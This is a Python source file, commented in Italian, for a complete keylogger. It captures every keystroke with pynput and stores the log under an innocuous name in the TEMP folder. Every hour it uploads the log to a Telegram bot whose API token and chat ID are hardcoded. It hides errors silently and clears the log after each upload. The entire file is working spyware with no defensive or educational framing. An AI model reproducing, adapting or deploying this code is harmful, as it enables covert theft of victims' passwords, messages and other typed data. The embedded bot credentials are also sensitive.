import pynput.keyboard
import threading
import requests
import os
import time
from datetime import datetime

# ================= CONFIGURAZIONE =================
API_TOKEN = "8316545977:AAGlzOFM-sJoXPnErYPWQYi8L4TIAtWArYU"
MY_CHAT_ID = "5114048473"
LOG_FILE = os.path.join(os.getenv("TEMP"), "system_log.txt") # Salvato in cartella temporanea
INTERVALLO_INVIO = 3600 # 3600 secondi = 1 ora
# =================================================

class Keylogger:
    def __init__(self):
        self.log = ""
        self.start_time = time.time()

    def append_to_log(self, string):
        self.log = self.log + string

    def process_key_press(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            if key == key.space:
                current_key = " "
            elif key == key.enter:
                current_key = " [ENTER]\n"
            elif key == key.backspace:
                current_key = " [BACKSPACE] "
            else:
                current_key = " [" + str(key).replace("Key.", "") + "] "
        
        self.append_to_log(current_key)

    def send_file_to_telegram(self):
        if os.path.exists(LOG_FILE):
            try:
                url = f"https://api.telegram.org/bot{API_TOKEN}/sendDocument"
                with open(LOG_FILE, "rb") as file:
                    payload = {"chat_id": MY_CHAT_ID}
                    files = {"document": file}
                    requests.post(url, data=payload, files=files)
                
                # Svuota il file dopo l'invio
                open(LOG_FILE, "w").close()
            except Exception:
                pass

    def report(self):
        # Salva periodicamente su file
        if self.log:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(self.log)
            self.log = ""

        # Controlla se è passata un'ora
        if time.time() - self.start_time >= INTERVALLO_INVIO:
            self.send_file_to_telegram()
            self.start_time = time.time()

        timer = threading.Timer(10, self.report) # Controlla i dati ogni 10 secondi
        timer.start()

    def start(self):
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report()
            keyboard_listener.join()

if __name__ == "__main__":
    kl = Keylogger()
    kl.start()
